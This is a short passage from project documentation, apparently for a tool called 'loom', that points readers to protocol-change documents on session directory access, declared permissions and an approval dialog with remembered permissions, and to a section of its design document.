(the action on the wire and the echo),
[040](../../protocol-change/040-session-directory-access.md) (directory
additions and declared permissions) and
[041](../../protocol-change/041-session-approval-dialog.md) (the dialog and
remembered permissions) hold the wire contracts. Design intent is in
`docs/loom-design.md` §5.3.
